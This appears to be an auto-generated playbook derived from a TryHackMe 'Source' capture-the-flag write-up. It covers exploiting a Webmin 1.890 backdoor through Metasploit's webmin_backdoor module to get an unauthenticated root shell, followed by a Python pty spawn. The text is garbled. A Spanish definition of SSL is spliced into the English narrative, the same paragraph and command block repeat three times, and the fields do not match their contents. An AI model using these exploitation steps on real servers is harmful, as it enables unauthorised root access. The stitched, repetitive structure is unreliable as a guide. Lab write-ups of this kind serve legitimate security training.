# Source

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-529E899EF951509B`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Source.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Source.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

10000/tcp open http syn-ack MiniServ 1.890 (Webmin httpd)

## Concept

10000/tcp open http syn-ack MiniServ 1.890 (Webmin httpd)

## Objective

Reproduce the documented solution for Source and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- metasploit
- metasploit (command 2)
- metasploit (command 3)

## Tools

python

## Phases

### analysis: metasploit

There are several exploits that will require valid credentials, that we don’t have. Let’s use the webmin_backdoor exploit, which does not require credentials. SSL Es el acrónimo de Secure Sockets Layer, capa de sockets seguros. Protocolo para navegadores web y servidores que permite la autenticación, encriptación y desencriptación de datos enviados a través de Internet. This exploit directly gives us a privileged shell and we don’t even need a privesc* root@source:/usr/share/webmin/# ==<REDACTED_FLAG>

Documented artifact:
whoami

**Expected:** msfconsole -q
...
use 5
...
show options
...
set rhost *machine-ip*
...
set ssl true
...
set rport 10000
...
set lhost *vpn-ip*
...
run
...
which python

### analysis: metasploit (command 2)

There are several exploits that will require valid credentials, that we don’t have. Let’s use the webmin_backdoor exploit, which does not require credentials. SSL Es el acrónimo de Secure Sockets Layer, capa de sockets seguros. Protocolo para navegadores web y servidores que permite la autenticación, encriptación y desencriptación de datos enviados a través de Internet. This exploit directly gives us a privileged shell and we don’t even need a privesc* root@source:/usr/share/webmin/# ==<REDACTED_FLAG>

```bash
python -c "import pty;pty.spawn('/bin/bash')"
```

**Expected:** msfconsole -q
...
use 5
...
show options
...
set rhost *machine-ip*
...
set ssl true
...
set rport 10000
...
set lhost *vpn-ip*
...
run
...
which python

### analysis: metasploit (command 3)

There are several exploits that will require valid credentials, that we don’t have. Let’s use the webmin_backdoor exploit, which does not require credentials. SSL Es el acrónimo de Secure Sockets Layer, capa de sockets seguros. Protocolo para navegadores web y servidores que permite la autenticación, encriptación y desencriptación de datos enviados a través de Internet. This exploit directly gives us a privileged shell and we don’t even need a privesc* root@source:/usr/share/webmin/# ==<REDACTED_FLAG>

```bash
ls -l /home
```

**Expected:** msfconsole -q
...
use 5
...
show options
...
set rhost *machine-ip*
...
set ssl true
...
set rport 10000
...
set lhost *vpn-ip*
...
run
...
which python

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Source.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Source.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
